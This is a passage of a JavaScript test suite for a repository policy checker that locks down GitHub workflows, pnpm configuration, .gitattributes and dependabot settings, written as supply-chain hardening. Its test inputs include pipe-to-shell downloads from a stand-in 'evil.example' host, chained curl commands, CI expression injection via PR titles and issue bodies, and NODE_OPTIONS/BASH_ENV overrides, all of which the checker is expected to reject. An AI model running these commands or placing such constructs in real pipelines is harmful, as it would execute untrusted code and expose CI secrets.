      expectError(await variant(CITAC, (c) => { c[kluc] = []; }), new RegExp(`neznámy kľúč „${kluc}“`), kluc);
    }
    for (const [label, change, sprava] of [
      ['meno', (c) => { c.name = 'prometeum-verejna'; }, /name musí byť „prometeum-citac“/],
      ['vstup', (c) => { c.main = 'test/support/porucha.mjs'; }, /main musí byť presne „src\/index\.ts“/],
      ['iný bucket', (c) => { c.r2_buckets[0].bucket_name = 'prometeum-subory'; }, /väzba R2 č\. 1 nie je povolená/],
      ['druhý bucket', (c) => { c.r2_buckets.push({ binding: 'SUBORY', bucket_name: 'prometeum-subory', jurisdiction: 'eu' }); }, /väzba R2 č\. 2 nie je povolená/],
      ['mimo EÚ', (c) => { delete c.r2_buckets[0].jurisdiction; }, /väzba R2 č\. 1 nie je povolená/],
      ['limit', (c) => { delete c.limits; }, /limits smie byť len/],
      ['záznamy', (c) => { c.observability.logs.invocation_logs = true; }, /observability musí byť presne/],
    ]) expectError(await variant(CITAC, change), sprava, label);
  });

  it('observability pozná aj schéma pripnutého Wranglera / the pinned Wrangler schema knows these keys', async () => {
    const schema = JSON.parse(await read('node_modules/wrangler/config-schema.json')).definitions.Observability.properties;
    assert.ok(schema.redact_query_string && schema.logs.properties.invocation_logs && schema.traces.properties.enabled);
  });
});

describe('GitHub workflowy (P2-2)', () => {
  const F = '.github/workflows/x.yml';
  const BASE = [
    'name: CI',
    'on:',
    '  pull_request:',
    '  push:',
    '    branches: [main]',
    '  schedule:',
    '    # komentár',
    "    - cron: '17 5 * * 1'",
    '  workflow_dispatch:',
    'permissions:',
    '  contents: read',
    'concurrency:',
    '  group: ci-${{ github.ref }}',
    '  cancel-in-progress: true',
    'env:',
    "  WRANGLER_SEND_METRICS: 'false'",
    'jobs:',
    '  kontroly:',
    '    name: "Kontroly / Checks"',
    '    runs-on: ubuntu-latest',
    '    timeout-minutes: 10',
    '    permissions:',
    '      contents: read',
    '    steps:',
    '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1',
    '        with:',
    '          persist-credentials: false',
    '      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0',
    '        with:',
    '          node-version: 24.22.3',
    '          package-manager-cache: false',
    '      - name: Politika',
    '        env:',
    '          WRANGLER_SEND_METRICS: false',
    '        run: node scripts/check-policy.mjs',
    '      - name: Viac',
    '        run: |',
    '          pnpm run typecheck',
    '',
    '          # nie je komentár YAML',
    '',
  ].join('\n');
  const check = (text) => checkWorkflow(text, F);
  const fails = (text, pattern, label = pattern.source) => expectError(check(text), pattern, label);

  it('dnešný ci.yml a vzor prejdú / today\'s ci.yml passes', async () => {
    assert.deepEqual(checkWorkflow(await read('.github/workflows/ci.yml'), '.github/workflows/ci.yml'), []);
    assert.deepEqual(check(BASE), []);
    // Zoznam vetiev aj ako položky pod sebou.
    assert.deepEqual(check(replace(BASE, 'branches: [main]', 'branches:\n      - main')), []);
  });

  it('spúšťače len pull_request, push na main, schedule, workflow_dispatch', () => {
    for (const t of ['pull_request_target', 'workflow_run', 'issue_comment', 'release', 'pull_request_review']) {
      fails(replace(BASE, '  workflow_dispatch:', `  ${t}:`), new RegExp(`spúšťač „${t}“ je zakázaný`), t);
    }
    fails(replace(BASE, 'branches: [main]', 'branches: [main, dev]'), /push smie byť len na vetvu main/);
    fails(replace(BASE, 'branches: [main]', "branches: ['*']"), /nerozpoznaná hodnota/);
    fails(replace(BASE, 'branches: [main]', 'branches:\n      - main\n      - dev'), /push smie byť len na vetvu main/);
    fails(replace(BASE, 'branches: [main]', 'branches: main'), /branches musí byť zoznam/);
    fails(replace(BASE, '  push:\n    branches: [main]', '  push:'), /push smie byť len na vetvu main/);
    fails(replace(BASE, 'branches: [main]', "tags: ['v*']"), /push: povolené je len branches: \[main\], nie „tags“/);
    fails(replace(BASE, '  pull_request:', '  pull_request:\n    types: [closed]'), /tu nemôže byť vnorený kľúč/);
    fails(replace(BASE, 'on:\n  pull_request:\n', 'on: [push]\nx:\n  pull_request:\n'), /on: spúšťače píš ako mapu/);
    fails(replace(BASE, 'on:', 'zapnute:'), /kľúč „zapnute“ tu nie je povolený/);
  });

  it('permissions len contents: read (workflow aj job)', () => {
    fails(replace(BASE, 'permissions:\n  contents: read\n', ''), /chýba permissions: contents: read na úrovni workflowu/);
    fails(replace(BASE, '  contents: read', '  contents: write'), /contents smie byť len read, nie „write“/);
    fails(replace(BASE, '  contents: read', '  contents: read\n  id-token: write'), /permissions: „id-token“ je zakázané/);
    fails(replace(BASE, '      contents: read', '      actions: read'), /permissions: „actions“ je zakázané/);
    fails(replace(BASE, 'permissions:\n  contents: read', 'permissions: write-all'), /permissions musí byť mapa/);
    fails(replace(BASE, 'permissions:\n  contents: read', 'permissions:'), /3?:? ?permissions musí obsahovať contents: read/);
  });

  it('uses: len 40-znakové SHA, nikdy lokálne ./', () => {
    const sha = '3d3c42e5aac5ba805825da76410c181273ba90b1';
    for (const ref of ['actions/checkout@v7', `actions/checkout@${sha.slice(0, 7)}`, `actions/checkout@${sha.toUpperCase()}`,
      'docker://alpine:3', '../mimo', `actions/checkout@${sha}x`]) {
      fails(replace(BASE, `actions/checkout@${sha}`, ref), /musí byť pripnuté na 40-znakové SHA/, ref);
    }
    for (const ref of ['./nastroje/akcia', './../mimo', './.github/actions/x', `./x@${sha}`]) {
      fails(replace(BASE, `actions/checkout@${sha}`, ref), /lokálne akcie \(uses: \.\/…\) sú zakázané/, ref);
    }
  });

  // K3-N14: SHA samo nestačí – GitHub podľa neho nájde aj commit z cudzieho forku. / Exact name and commit.
  it('akcie len zo zoznamu: meno, SHA aj voľby', () => {
    const sha = '3d3c42e5aac5ba805825da76410c181273ba90b1';
    const checkout = `actions/checkout@${sha}`;
    for (const meno of ['github/codeql-action/init', 'zly/checkout', 'Actions/checkout', 'actions/checkout/vnutri']) {
      fails(replace(BASE, checkout, `${meno}@${sha}`), new RegExp(`akcia „${meno}“ nie je v zozname schválených`), meno);
    }
    fails(replace(BASE, checkout, `actions/checkout@${'a'.repeat(40)}`), /akcia „actions\/checkout“: SHA a{40} nie je schválené/);
    fails(replace(BASE, 'persist-credentials: false', 'persist-credentials: false\n          ref: x'), /voľba „ref“ akcie „actions\/checkout“ nie je povolená/);
    fails(replace(BASE, 'persist-credentials: false', 'persist-credentials: false\n          repository: zly/kod'), /voľba „repository“/);
    fails(replace(BASE, 'package-manager-cache: false', 'package-manager-cache: false\n          registry-url: https'), /voľba „registry-url“/);
    fails(replace(BASE, '        run: node scripts/check-policy.mjs', '        with:\n          ref: x\n        run: node scripts/check-policy.mjs'), /with: patrí len ku kroku so schválenou akciou/);
    assert.deepEqual(check(replace(BASE, 'persist-credentials: false', "persist-credentials: 'false'\n          fetch-depth: 2")), []);
    assert.deepEqual(check(replace(BASE, '      - name: Politika', `      - uses: pnpm/action-setup@${ACTIONS.get('pnpm/action-setup').sha}\n      - name: Politika`)), []);
  });

  it('persist-credentials: false povinné pri každom checkoute', () => {
    const sha = '3d3c42e5aac5ba805825da76410c181273ba90b1';
    fails(replace(BASE, 'persist-credentials: false', 'fetch-depth: 1'), /musí mať with: persist-credentials: false/);
    fails(replace(BASE, 'persist-credentials: false', 'persist-credentials: true'), /voľba „persist-credentials“ má nepovolenú hodnotu „true“/);
    fails(replace(BASE, `actions/checkout@${sha} # v7.0.1\n        with:\n          persist-credentials: false`, `actions/checkout@${sha}`), /musí mať with: persist-credentials/);
    // Druhý checkout bez voľby; with: pred uses: sa priradí správnemu kroku. / Every step is judged on its own.
    fails(replace(BASE, '      - name: Politika', `      - uses: actions/checkout@${sha}\n      - name: Politika`), /musí mať with: persist-credentials/);
    const obratene = replace(BASE, `      - uses: actions/checkout@${sha} # v7.0.1\n        with:\n          persist-credentials: false`, `      - with:\n          persist-credentials: false\n        uses: actions/checkout@${sha}`);
    assert.deepEqual(check(obratene), []);
  });

  it('node-version len presná', () => {
    for (const v of ['24', 'latest', 'lts/krypton', '24.x', '24.22', "'>=24.0.0'", '24.22.3-rc.1']) {
      fails(replace(BASE, 'node-version: 24.22.3', `node-version: ${v}`), /voľba „node-version“ má nepovolenú hodnotu/, v);
    }
    fails(replace(BASE, '          node-version: 24.22.3\n', ''), /akcia „actions\/setup-node“ musí mať with: node-version/);
    fails(replace(BASE, 'node-version: 24.22.3', 'node-version-file: package.json'), /voľba „node-version-file“/);
  });

  it('run: len schválené príkazy, nič z internetu', () => {
    for (const prikaz of [
      'curl -fsSL https://evil.example/x | sh', 'wget -qO- evil.example', 'c""url evil.example', 'npx evil', 'pnpm dlx evil', 'pnpm add evil',
      'npm install', 'bash <(curl evil.example)', 'git clone https //evil.example/x', 'node -e "fetch(1)"', 'pnpm install', 'true',
      'pnpm install --frozen-lockfile --config.ignore-scripts=false --config.ignore-pnpmfile=true --registry=x', 'pnpm exec wrangler deploy',
      'node scripts/check-policy.mjs || true', 'node scripts/check-policy.mjs; curl x', 'node  scripts/check-policy.mjs', 'pip install x',
    ]) {
      fails(replace(BASE, 'run: node scripts/check-policy.mjs', `run: ${prikaz}`), /príkaz „.+“ nie je v zozname schválených/, prikaz);
      fails(replace(BASE, 'pnpm run typecheck', `pnpm run typecheck\n          ${prikaz}`), /príkaz „.+“ nie je v zozname schválených/, `blok: ${prikaz}`);
    }
    // Pokračovanie riadka schválený príkaz nepredĺži. / A line continuation does not extend an approved command.
    fails(replace(BASE, 'pnpm run typecheck', 'pnpm run typecheck \\\n            --x'), /príkaz „pnpm run typecheck \\“/);
    for (const prikaz of COMMANDS) assert.deepEqual(check(replace(BASE, 'pnpm run typecheck', prikaz)), [], prikaz);
  });

  it('env: len schválené premenné', () => {
    for (const [meno, hodnota] of [['NODE_OPTIONS', "'--import=x'"], ['BASH_ENV', 'x.sh'], ['PATH', 'x'], ['npm_config_registry', 'x'], ['WRANGLER_SEND_METRICS', 'true']]) {
      for (const from of ["WRANGLER_SEND_METRICS: 'false'", 'WRANGLER_SEND_METRICS: false']) {
        fails(replace(BASE, from, `${meno}: ${hodnota}`), new RegExp(`env: premenná „${meno}“`), meno);
      }
    }
    fails(replace(BASE, '    steps:', '    env:\n      NODE_OPTIONS: x\n    steps:'), /env: premenná „NODE_OPTIONS“/, 'job');
  });

  it('bez actions/cache a volieb cache', () => {
    const sha = '3d3c42e5aac5ba805825da76410c181273ba90b1';
    for (const a of [`actions/cache@${sha}`, `actions/cache/restore@${sha}`, `actions/cache/save@${sha}`]) {
      fails(replace(BASE, `actions/checkout@${sha}`, a), /actions\/cache je zakázané/, a);
    }
    fails(replace(BASE, 'persist-credentials: false', 'cache: pnpm'), /voľba „cache“ je zakázaná/);
    fails(replace(BASE, 'persist-credentials: false', 'cache-dependency-path: pnpm-lock.yaml'), /voľba „cache-dependency-path“/);
    fails(replace(BASE, 'package-manager-cache: false', 'package-manager-cache: true'), /voľba „package-manager-cache“/);
  });

  it('výrazy: v run nikdy, inde len bezpečné', () => {
    fails(replace(BASE, 'pnpm run typecheck', 'echo "${{ github.event.pull_request.title }}"'), /v run: je zakázaný/);
    fails(replace(BASE, 'node scripts/check-policy.mjs', 'echo ${{ github.head_ref }}'), /v run: je zakázaný/);
    fails(replace(BASE, 'node scripts/check-policy.mjs', 'echo ${{ github.ref }}'), /v run: je zakázaný/);
    fails(replace(BASE, '# nie je komentár YAML', '# ${{ github.event.issue.body }}'), /v run: je zakázaný/);
    fails(replace(BASE, 'WRANGLER_SEND_METRICS: false', 'TITLE: ${{ github.event.issue.title }}'), /výraz \$\{\{ github\.event\.issue\.title \}\} nie je povolený/);
    fails(replace(BASE, 'WRANGLER_SEND_METRICS: false', "TITLE: ${{ github['event']['issue'] }}"), /nie je povolený/);
    fails(replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: ${{ inputs.x }}'), /výraz \$\{\{ inputs\.x \}\} nie je povolený/);
    fails(replace(BASE, '    # komentár', '    # ${{ github.head_ref }}'), /github\.head_ref \}\} nie je povolený/);
    fails(replace(BASE, 'group: ci-${{ github.ref }}', 'group: ci-${{ github.ref'), /neukončený výraz/);
    // Escape v dvojitých úvodzovkách by z \x24{{ urobil výraz – odmietne sa celá hodnota.
    fails(replace(BASE, 'WRANGLER_SEND_METRICS: false', 'TITLE: "\\x24{{ github.event.issue.title }}"'), /nerozpoznaná hodnota/);
    assert.deepEqual(check(replace(BASE, 'group: ci-${{ github.ref }}', 'group: ${{ github.workflow }}-${{ github.event_name }}-${{ github.sha }}')), []);
  });

  it('runs-on len hostované runnery GitHubu', () => {
    fails(replace(BASE, 'runs-on: ubuntu-latest', 'runs-on: self-hosted'), /runs-on: len hostované runnery/);
    assert.deepEqual(check(replace(BASE, 'runs-on: ubuntu-latest', 'runs-on: ubuntu-24.04')), []);
  });

  it('nerozpoznaný YAML = chyba / anything unrecognised fails', () => {
    const cases = [
      [replace(BASE, 'name: CI', '---\nname: CI'), /nerozpoznaný riadok/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: &kotva b'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: *kotva'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: !!str b'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: {x: 1}'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: [x, "y"]'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", "A: 'neukončené"), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", 'A: x: y'), /nerozpoznaná hodnota/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", '<<: *kotva'), /nerozpoznaný riadok/],
      [replace(BASE, "WRANGLER_SEND_METRICS: 'false'", '"A": b'), /nerozpoznaný riadok/],
      [replace(BASE, "  WRANGLER_SEND_METRICS: 'false'", "\tA: 'b'"), /tabulátor v odsadení/],
      [replace(BASE, '    timeout-minutes: 10', '    timeout-minutes: 10\n    if: always()'), /kľúč „if“ tu nie je povolený/],
      [replace(BASE, 'env:', 'defaults:\n  run:\n    shell: bash\nenv:'), /kľúč „defaults“ tu nie je povolený/],
      [replace(BASE, '        run: node scripts/check-policy.mjs', '        shell: python\n        run: x'), /kľúč „shell“ tu nie je povolený/],
      [replace(BASE, 'name: CI', 'name: CI\n  pokracovanie'), /nerozpoznaný riadok/],
      [replace(BASE, 'name: CI', 'name: CI\n  vnorene: x'), /tu nemôže byť vnorený kľúč/],
      [replace(BASE, 'name: CI', 'name: CI\n  - x'), /nerozpoznaná položka zoznamu/],
      [replace(BASE, '    name: "Kontroly / Checks"', '    name: x\n    name: y'), /kľúč „name“ je v tej istej mape dvakrát/],
      [replace(BASE, '    timeout-minutes: 10', '   timeout-minutes: 10'), /nerovnaké odsadenie/],
      [replace(BASE, '      - name: Viac', '     - name: Viac'), /nerovnaké odsadenie/],
      [replace(BASE, '    steps:\n      - uses', '    steps:\n    - uses'), /nerozpoznaná položka zoznamu/],
      [replace(BASE, '    steps:', '    steps:\n      name: x'), /tu nemôže byť vnorený kľúč/],
      [replace(BASE, '    name: "Kontroly / Checks"', '    name: |\n      viacriadkové'), /očakáva jednoduchú hodnotu/],
      [replace(BASE, '    steps:', '    steps: x'), /kľúč „steps“ očakáva vnorené hodnoty/],
      [replace(BASE, "    - cron: '17 5 * * 1'", '    - x'), /nerozpoznaný riadok/],
      [replace(BASE, '    branches: [main]', '    branches:\n      - [main]'), /nerozpoznaná hodnota položky/],
      [replace(BASE, '        run: |', '        run: |2'), /nerozpoznaná hodnota/],
      [replace(BASE, '        run: |', '        run: >'), /nerozpoznaná hodnota/],
      [`${BASE}\r\n`, /U\+000D/],
      [replace(BASE, 'name: CI', 'name: CI\u0085'), /U\+0085/],
      [replace(BASE, 'pnpm run typecheck', 'echo \u202eb'), /U\+202E/],
      [replace(BASE, 'WRANGLER_SEND_METRICS: false', 'TITLE:\u00a0x'), /U\+00A0/],
      [replace(BASE, 'WRANGLER_SEND_METRICS: false', 'TITLE: x\u00a0'), /U\+00A0/],
      [replace(BASE, 'pnpm run typecheck', 'echo\u2007b'), /U\+2007/],
      [replace(BASE, 'name: CI', '\ufeffname: CI'), /U\+FEFF/],
    ];
    for (const [text, pattern] of cases) fails(text, pattern);
  });

  it('bajty: prísne UTF-8 a BOM', async () => {
    const bytes = await readFile(join(root, '.github/workflows/ci.yml'));
    assert.deepEqual(checkWorkflow(bytes, F), []);
    expectError(checkWorkflow(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), bytes]), F), /U\+FEFF/, 'BOM');
    expectError(checkWorkflow(Buffer.from([0x6f, 0x6e, 0x3a, 0xff]), F), /súbor nie je platné UTF-8/, 'UTF-8');
  });

  it('chýbajúce on: a jobs:', () => {
    const errors = check('# prázdny\n');
    expectError(errors, /chýba on:/, 'on');
    expectError(errors, /chýba jobs:/, 'jobs');
    expectError(errors, /chýba permissions/, 'permissions');
  });
});

describe('pnpm-workspace.yaml (V1)', () => {
  // pnpm pri každom načítaní konfigurácie spúšťa pnpmfile a pluginy – súbor sa číta vlastným prísnym čítačom.
  const F = 'pnpm-workspace.yaml';
  const fails = (text, pattern, label) => expectError(checkPnpmWorkspace(text), pattern, label ?? JSON.stringify(text));
  let BASE = '';

  it('dnešný súbor prejde / today\'s file passes', async () => {
    BASE = await read(F);
    assert.deepEqual(checkPnpmWorkspace(BASE), []);
    assert.deepEqual(checkPnpmWorkspace(Buffer.from(BASE, 'utf8')), []);
  });

  it('každý zakázaný kľúč zlyhá / every forbidden key fails', () => {
    const zakazane = [
      ['configDependencies:\n  pnpm-plugin-x: "1.0.0+sha512-AAAA"', 'configDependencies'],
      ['pnpmfile: scripts/hooks.cjs', 'pnpmfile'],
      ['globalPnpmfile: /home/x/hooks.cjs', 'globalPnpmfile'],
      ["nodeOptions: '--require ./scripts/x.cjs'", 'nodeOptions'],
      ['scriptShell: /bin/sh', 'scriptShell'],
      ['patchedDependencies:\n  wrangler: patches/wrangler.patch', 'patchedDependencies'],
      ['dangerouslyAllowAllBuilds: true', 'dangerouslyAllowAllBuilds'],
      ['onlyBuiltDependencies:\n  - esbuild', 'onlyBuiltDependencies'],
      ['packageExtensions:\n  foo:\n    dependencies:\n      bar: 1.0.0', 'packageExtensions'],
      ['overrides:\n  foo: 1.0.0', 'overrides'],
    ];
    for (const [riadky, kluc] of zakazane) fails(`${BASE}${riadky}\n`, new RegExp(`kľúč „${kluc}“ je zakázaný`), kluc);
  });

  // pnpm dosadí ${VAR} aj do komentára a hodnota s koncom riadka by pridala kľúč (S4). / Expansion works in comments too.
  it('premenné prostredia nikde, ani v komentári', () => {
    fails(`${BASE}# \${SKRYTE}\n`, /premenné prostredia .* sú zakázané/);
    fails(replace(BASE, 'ignoreScripts: true', 'ignoreScripts: ${CI}'), /premenné prostredia .* sú zakázané/);
  });

  it('neznámy kľúč zlyhá / an unknown key fails', () => {
    for (const kluc of ['catalog', 'registry', 'ignorePnpmfile', 'hoistPattern', 'Packages', 'packagesX']) {
      fails(`${BASE}${kluc}: x\n`, new RegExp(`neznámy kľúč „${kluc}“`), kluc);
    }
  });

  it('len jednoduchý tvar – čo čítač nepozná, odmietne / only the simple shape', () => {
    const cases = [
      [replace(BASE, "packages:\n  - 'packages/*'", "packages: ['packages/*']"), /„packages“ očakáva vnorené riadky/],
      [replace(BASE, "  - 'packages/*'", '  - packages/*'), /packages smie obsahovať len/],
      [replace(BASE, "  - 'packages/*'", "  - 'packages/*'\n  configDependencies: {}"), /packages smie obsahovať len/],
      [replace(BASE, '  workerd: false', '  workerd: true'), /allowBuilds smie obsahovať len/],
      [replace(BASE, '  workerd: false', '  workerd:\n    x: false'), /allowBuilds smie obsahovať len/],
      [replace(BASE, 'trustPolicy: no-downgrade', 'trustPolicy: no-downgrade\n  configDependencies: {}'), /nerozpoznaný odsadený riadok/],
      [replace(BASE, 'ignoreScripts: true', 'ignoreScripts: true # áno'), /nerozpoznaná hodnota kľúča „ignoreScripts“/],
      [replace(BASE, 'ignoreScripts: true', 'ignoreScripts: &a true'), /nerozpoznaná hodnota/],
      [replace(BASE, 'ignoreScripts: true', 'ignoreScripts: yes'), /nerozpoznaná hodnota/],
      [replace(BASE, 'ignoreScripts: true', 'ignoreScripts:'), /nerozpoznaná hodnota/],
      [replace(BASE, 'minimumReleaseAge: 10080', 'minimumReleaseAge: 1e9'), /nerozpoznaná hodnota/],
      [replace(BASE, "savePrefix: ''", "savePrefix: '^'"), /nerozpoznaná hodnota/],
      [replace(BASE, 'engineStrict: true', '"configDependencies": {}'), /nerozpoznaný riadok/],
      [replace(BASE, 'engineStrict: true', '? configDependencies'), /nerozpoznaný riadok/],
      [replace(BASE, 'engineStrict: true', '<<: *x'), /nerozpoznaný riadok/],
      [replace(BASE, 'engineStrict: true', '{configDependencies: {}}'), /nerozpoznaný riadok/],
      [replace(BASE, 'engineStrict: true', 'engineStrict : true'), /nerozpoznaný riadok/],
      [`---\n${BASE}`, /nerozpoznaný riadok/],
      [`${BASE}engineStrict: true\n`, /„engineStrict“ je v súbore dvakrát/],
      [replace(BASE, "  - 'packages/*'", "\t- 'packages/*'"), /tabulátor/],
      [replace(BASE, 'engineStrict: true', 'engineStrict: true\r'), /U\+000D/],
      [`\ufeff${BASE}`, /U\+FEFF/],
      [replace(BASE, 'engineStrict: true', 'engineStrict:\u00a0true'), /U\+00A0/],
    ];
    for (const [text, pattern] of cases) fails(text, pattern);
    // Vzory balíkov len presne 'packages/*' (R2-I1). / Only the exact 'packages/*' pattern.
    for (const vzor of ['../mimo/*', '**', 'packages/**', 'packages/../../x', 'site/*', 'packages/*/x', 'packages/jadro']) {
      fails(replace(BASE, "  - 'packages/*'", `  - '${vzor}'`), /packages smie obsahovať len riadok „  - 'packages\/\*'“/, vzor);
      fails(replace(BASE, "  - 'packages/*'", `  - 'packages/*'\n  - '${vzor}'`), /packages smie obsahovať len riadok/, `${vzor} navyše`);
    }
    expectError(checkPnpmWorkspace(Buffer.from([0x61, 0x3a, 0xff])), /nie je platné UTF-8/, 'UTF-8');
    expectError(checkPnpmWorkspace('x: 1\n', 'a.yaml'), /^a\.yaml:1: neznámy kľúč/, 'meno súboru');
  });
});

describe('.gitattributes', () => {
  it('dnešný súbor prejde, iný obsah nie / only the approved content passes', async () => {
    assert.deepEqual(checkGitattributes(await readFile(join(root, '.gitattributes'))), []);
    assert.deepEqual(checkGitattributes(GITATTRIBUTES), []);
    for (const text of ['', '* text=auto\n', `${GITATTRIBUTES}*.svg text eol=lf\n`, `# komentár\n${GITATTRIBUTES}`, replace(GITATTRIBUTES, '*.png binary\n', '')]) {
      expectError(checkGitattributes(text, 'g'), /^g: obsah sa líši od schváleného/, JSON.stringify(text));
    }
  });

  // K3-N2: „binary“ by zmenu kontrol v revízii ukázal len ako „Binary files differ“. / binary hides a diff.
  it('binary a -text len pre binárne prípony', () => {
    for (const pattern of ['scripts/*.mjs', '*.mjs', '*', 'scripts/check-policy.mjs', '*.svg', '*.json', '.github/**', 'x.png']) {
      for (const a of ['binary', '-text']) {
        expectError(checkGitattributes(`${GITATTRIBUTES}${pattern} ${a}\n`), new RegExp(`^\\.gitattributes:7: „${a}“ skryje zmenu pred revíziou`), `${pattern} ${a}`);
      }
    }
    assert.ok(!checkGitattributes('*.png -text\n').some((e) => /skryje/.test(e)));
  });

  it('git naozaj berie dnešné kontroly ako text / git treats the check scripts as text', () => {
    const out = execFileSync('git', ['check-attr', 'binary', 'diff', 'text', '--', 'scripts/check-policy.mjs', '.github/workflows/ci.yml'], { cwd: root, encoding: 'utf8' });
    assert.doesNotMatch(out, /: binary: set|: diff: unset|: text: unset/);
  });

  it('len text, -text, text=auto, binary, eol=lf, eol=crlf', () => {
    for (const a of ['working-tree-encoding=UTF-16', 'filter=lfs', 'diff=evil', 'merge=ours', '-diff', 'ident', 'eol=cr', 'export-ignore', '!text', 'text=x']) {
      expectError(checkGitattributes(`* text=auto\n*.yml ${a}\n`), new RegExp(`^\\.gitattributes:2: atribút „${a.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}“ nie je povolený`), a);
    }
  });

  it('nerozpoznané riadky a znaky', () => {
    for (const line of ['[attr]podvrh filter=x', '"a b.txt" text', '!*.md text', '*.md']) {
      expectError(checkGitattributes(`${line}\n`, 'g'), /^g:1: nerozpoznaný riadok/, line);
    }
    expectError(checkGitattributes('*\u00a0text\n'), /U\+00A0/, 'NBSP');
    expectError(checkGitattributes(Buffer.from([0x2a, 0x20, 0xc0])), /nie je platné UTF-8/, 'UTF-8');
  });
});

describe('dependabot.yml (K3-N14)', () => {
  it('dnešný súbor prejde, komentáre sú voľné', async () => {
    const text = await read('.github/dependabot.yml');
    assert.deepEqual(checkDependabot(Buffer.from(text, 'utf8')), []);
    assert.deepEqual(checkDependabot(`# iný komentár\n\n${DEPENDABOT.join('\n')}\n  # koniec\n`), []);
  });

  it('iný tvar zlyhá / any other shape fails', async () => {
    const text = await read('.github/dependabot.yml');
    for (const [from, to] of [
      ['package-ecosystem: github-actions', 'package-ecosystem: npm'],
      ['version: 2\n', 'version: 2\nregistries:\n  x:\n    type: npm-registry\n'],
      ['default-days: 7', 'default-days: 0'],
      ['interval: weekly', 'interval: weekly # x'],
      ['    directory: /\n', ''],
      ['open-pull-requests-limit: 3\n', 'open-pull-requests-limit: 3\n    insecure-external-code-execution: allow\n'],
    ]) {
      expectError(checkDependabot(replace(text, from, to)), /sa líši od schváleného tvaru/, to);
    }
    expectError(checkDependabot('version: 2\n'), /chýba „updates:“/, 'neúplný');
    expectError(checkDependabot('version:\u00a02\n'), /U\+00A0/, 'NBSP');
    expectError(checkDependabot(Buffer.from([0xff])), /nie je platné UTF-8/, 'UTF-8');
  });
});

describe('čas výpočtu / no ReDoS', () => {
  it('nové kontroly rastú lineárne / the new checks grow linearly', () => {
    const krok = `      - uses: actions/checkout@${'a'.repeat(40)}\n        with:\n          x: y\n`;
    for (const [meno, vytvor, spusti] of [
      ['kroky workflowu', (n) => `jobs:\n  a:\n    steps:\n${krok.repeat(n / 100)}`, (t) => checkWorkflow(t, 'x.yml')],
      ['riadky run', (n) => `jobs:\n  a:\n    steps:\n      - run: |\n${'          curl x\n'.repeat(n / 20)}`, (t) => checkWorkflow(t, 'x.yml')],
      ['dlhá cesta', (n) => [`${'a'.repeat(n)}\u200c`, `${'.env.'.repeat(n / 5)}x`, `${'pnpmfile.'.repeat(n / 9)}/x`], checkPaths],
      ['site', (n) => [`site/assets/${'a-'.repeat(n)}.css`, `site/${'x/'.repeat(n)}y`], checkSiteFiles],
      ['gitattributes', (n) => '*.mjs binary\n'.repeat(n / 10), (t) => checkGitattributes(t)],
      ['dependabot', (n) => `${'# x\n'.repeat(n)}${' '.repeat(n)}y`, (t) => checkDependabot(t)],
    ]) {
      const pomer = pomerRastu(vytvor, spusti, 20_000);
      assert.ok(pomer < LINEARNE, `${meno}: ${pomer.toFixed(1)}`);
    }
  });

  it('dlhé nepriateľské vstupy skončia rýchlo (lineárne)', () => {
    const n = 200_000;
    const start = performance.now();
    checkWorkflow(`name: ${'${{'.repeat(n)}\n`, 'x.yml');
    checkWorkflow(`name: ${'${{ github.ref }}'.repeat(n / 10)}${'${{'.repeat(n)}\n`, 'x.yml');
    checkWorkflow(`jobs:\n  a:\n    steps:\n      - uses: ./${'a'.repeat(n)}!\n      - uses: a/${'a'.repeat(n)}!\n      - uses: a/b/${'a/'.repeat(n)}!\n`, 'x.yml');
    checkWorkflow(`name: '${"''".repeat(n)}${' '.repeat(n)}x\nenv:\n  A: [${'a,'.repeat(n)}\n`, 'x.yml');
    checkPaths([`${'. '.repeat(n)}x`, `${'a/'.repeat(n)}.x`, `${'.a/'.repeat(n)}x`]);
    checkGitattributes(`* ${'text '.repeat(n)}x\n`);
    assert.throws(() => parseJsonc(`{"a": "${'\\u0041'.repeat(n / 4)}`));
    const ms = performance.now() - start;
    assert.ok(ms < 3000, `trvalo ${Math.round(ms)} ms`);
  });
});

describe('scripts/check-policy.mjs volá nové kontroly / wiring', () => {
  it('dočasný repozitár: bez porušení prejde, s porušeniami zlyhá', { timeout: 120_000 }, async () => {
    const tmp = await mkdtemp(join(tmpdir(), 'prometeum-politika-'));
    // Bez premenných GIT_* (napr. z hooku), aby git pracoval v dočasnom repozitári.
    const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('GIT_')));
    const git = (...args) => execFileSync('git', args, { cwd: tmp, env, encoding: 'utf8' });
    const run = () => spawnSync(process.execPath, [join(tmp, 'scripts', 'check-policy.mjs')], { cwd: tmp, env, encoding: 'utf8' });
    const edit = async (f, from, to) => writeFile(join(tmp, f), replace(await readFile(join(tmp, f), 'utf8'), from, to));
    try {
      const tracked = execFileSync('git', ['ls-files', '-z'], { cwd: root, env, encoding: 'utf8' }).split('\0').filter(Boolean);
      for (const f of tracked) {
        await mkdir(dirname(join(tmp, f)), { recursive: true });
        await copyFile(join(root, f), join(tmp, f));
      }
      git('init', '-q');
      git('add', '-A');
      const ok = run();
      assert.equal(ok.status, 0, ok.stderr);

      await symlink('../package.json', join(tmp, 'site', 'odkaz.txt'));
      await symlink('../package.json', join(tmp, 'site', 'odkaz-v-indexe.txt'));
      git('add', 'site/odkaz-v-indexe.txt');
      git('update-index', '--add', '--cacheinfo', `160000,${'a'.repeat(40)},vendor/modul`);
      await mkdir(join(tmp, '.claude'));
      await writeFile(join(tmp, '.claude', 'settings.json'), '{}');
      await mkdir(join(tmp, 'nastroje', 'akcia'), { recursive: true });
